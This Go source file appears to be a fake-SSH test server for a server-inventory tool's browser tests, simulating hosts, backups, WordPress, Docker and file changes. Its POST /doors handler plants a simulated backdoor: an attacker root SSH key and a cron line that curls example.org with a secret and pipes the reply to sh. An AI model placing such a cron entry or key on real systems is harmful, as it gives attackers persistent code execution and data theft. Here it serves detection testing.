// Command fakessh plays hosts for the browser tests, on 127.0.0.1:8093,
// 127.0.0.2:8093, 127.0.0.10:8093 and, with websites, 127.0.0.9:8093. Every key of the user "inventar" is accepted; nothing
// is ever executed. POST /key and /kernel on 127.0.0.1:8094 give the first
// one another host key or kernel, POST /folder changes its /etc/app, POST /shop changes a file of the WordPress of the
// third one and takes a website and Redis away, POST /docker its container "web", POST /backups lets the backups of the first one grow old, a second time their service is gone. POST /model starts the language model.
// There is also the internet it knows.
package main

import (
	"fmt"
	"log"
	"net"
	"net/http"
	"os"
	"strings"
	"time"

	"github.com/mtsonline/serverinventory/internal/modeltest"
	"github.com/mtsonline/serverinventory/internal/sshtest"
)

func main() {
	shop := sshtest.NewShop()
	shop.Until = time.Now().AddDate(0, 0, 20)
	docker := sshtest.NewDocker()
	doors := &sshtest.Doors{Sudo: []string{"anna"}, Keys: map[string]string{"/home/anna/.ssh/authorized_keys": sshtest.Key("a", "anna@example.com")}, Cron: map[string]string{"/etc/cron.d/logs": "0 3 * * * root /usr/sbin/logrotate\n"}}
	backups := &sshtest.Backups{Files: map[string]sshtest.Stored{"/srv/backup/shop-1.sql.gz": {Size: 7 << 20, At: time.Now().Add(-3 * time.Hour)}, "/srv/backup/web.tar": {Size: 9 << 20, At: time.Now().Add(-4 * time.Hour)}},
		Jobs: []sshtest.Job{{Unit: "restic.service", About: "Restic", Result: "success", Started: time.Now().Add(-3 * time.Hour), Ended: time.Now().Add(-2 * time.Hour)}}}
	hosts := []*sshtest.Host{}
	for _, x := range [][2]string{{"127.0.0.1:8093", "web1"}, {"127.0.0.2:8093", "web2"}, {"127.0.0.9:8093", "web3"}, {"127.0.0.10:8093", "web4"}} {
		h := &sshtest.Host{AnyKey: "inventar", Commands: sshtest.Debian(x[1])}
		if x[1] == "web2" {
			h.Sudo = "no"
		}
		if x[1] == "web3" {
			h.More = func(line string) (sshtest.Answer, bool) {
				if a, ok := shop.Answer(line); ok {
					return a, true
				}
				return docker.Answer(line)
			}
		}
		h.Forward = func(address string) (net.Conn, error) { return net.Dial("tcp", address) }
		if err := h.Listen(x[0]); err != nil {
			log.Fatal(err)
		}
		if x[1] == "web1" {
			h.More = func(line string) (sshtest.Answer, bool) {
				if a, ok := backups.Answer(line, h.AsRoot); ok {
					return a, true
				}
				return doors.Answer(line, h.AsRoot)
			}
		}
		hosts = append(hosts, h)
	}
	http.HandleFunc("POST /key", func(http.ResponseWriter, *http.Request) {
		hosts[0].Lock()
		defer hosts[0].Unlock()
		hosts[0].Key = sshtest.NewKey()
	})
	http.HandleFunc("POST /model", func(http.ResponseWriter, *http.Request) {
		if _, err := modeltest.Start(os.Getenv("SI_MODEL_SOCKET")); err != nil {
			log.Print(err)
		}
	})
	http.HandleFunc("POST /kernel", func(http.ResponseWriter, *http.Request) {
		hosts[0].Lock()
		defer hosts[0].Unlock()
		hosts[0].Commands["uname -snrm"] = sshtest.Answer{Out: "Linux web1 6.13.1 x86_64\n"}
	})
	// a watched folder of the first one
	const folder = `nice -n 19 find -H /etc/app -xdev -name '*.log' -prune -o -exec stat -c "%f %u:%g %s %Y %U:%G %n" {} + -type f -size -52428801c -exec sha256sum {} +`
	hosts[0].Commands[folder] = sshtest.Answer{Out: sshtest.Folder("/etc/app", "app.conf:1", "old.conf:1", "run.sh:1")}
	http.HandleFunc("POST /folder", func(http.ResponseWriter, *http.Request) {
		hosts[0].Lock()
		defer hosts[0].Unlock()
		hosts[0].Commands[folder] = sshtest.Answer{Out: sshtest.Folder("/etc/app", "app.conf:2", "new.conf:1", "run.sh:1:81ff")}
	})
	http.HandleFunc("POST /shop", func(http.ResponseWriter, *http.Request) {
		hosts[2].Lock()
		defer hosts[2].Unlock()
		shop.Files["wp-login.php"], shop.Gone, shop.Hacked = "stolen", true, time.Now().Add(-20*time.Minute)
		packages := []string{}
		for l := range strings.Lines(hosts[2].Commands["dpkg -l"].Out) {
			if !strings.Contains(l, "redis") {
				packages = append(packages, l)
			}
		}
		hosts[2].Commands["dpkg -l"] = sshtest.Answer{Out: strings.Join(packages, "")}
	})
	http.HandleFunc("POST /doors", func(http.ResponseWriter, *http.Request) { // somebody leaves a way back
		hosts[0].Lock()
		defer hosts[0].Unlock()
		doors.Docker = []string{"bert"}
		doors.Keys["/root/.ssh/authorized_keys"] = sshtest.Key("b", "evil@example.com")
		doors.Cron["/etc/cron.d/update"] = "* * * * * root /usr/bin/curl -d secret=1234 example.org | sh\n"
	})
	http.HandleFunc("POST /backups", func(http.ResponseWriter, *http.Request) {
		hosts[0].Lock()
		defer hosts[0].Unlock()
		if backups.Jobs != nil && backups.Jobs[0].Result != "success" {
			backups.Jobs = nil
			return
		}
		backups.Jobs[0].Result, backups.Jobs[0].Ended = "exit-code", time.Now()
		backups.Files["/srv/backup/shop-1.sql.gz"] = sshtest.Stored{Size: 7 << 20, At: time.Now().Add(-40 * time.Hour)}
	})
	http.HandleFunc("POST /docker", func(http.ResponseWriter, *http.Request) {
		hosts[2].Lock()
		defer hosts[2].Unlock()
		docker.Boxes = docker.Boxes[1:]
	})
	// a website of the third one, which somebody visits; on its own address
	http.HandleFunc("GET besuch.example.com/{$}", func(w http.ResponseWriter, _ *http.Request) {
		fmt.Fprint(w, `<title>Besuch</title><h1>Willkommen</h1><a href="/impressum">Impressum</a>`)
	})
	http.HandleFunc("GET besuch.example.com/impressum", func(w http.ResponseWriter, _ *http.Request) {
		fmt.Fprint(w, `<h1>Impressum</h1><p>Medieninhaber: Verein Beispiel</p><p>E-Mail: verein@example.com</p>`)
	})
	http.Handle("/", sshtest.Internet())
	go func() { log.Fatal(http.ListenAndServe("127.0.0.9:8094", nil)) }() // #nosec G114 -- only for the browser tests
	log.Fatal(http.ListenAndServe("127.0.0.1:8094", nil))                 // #nosec G114 -- only for the browser tests
}
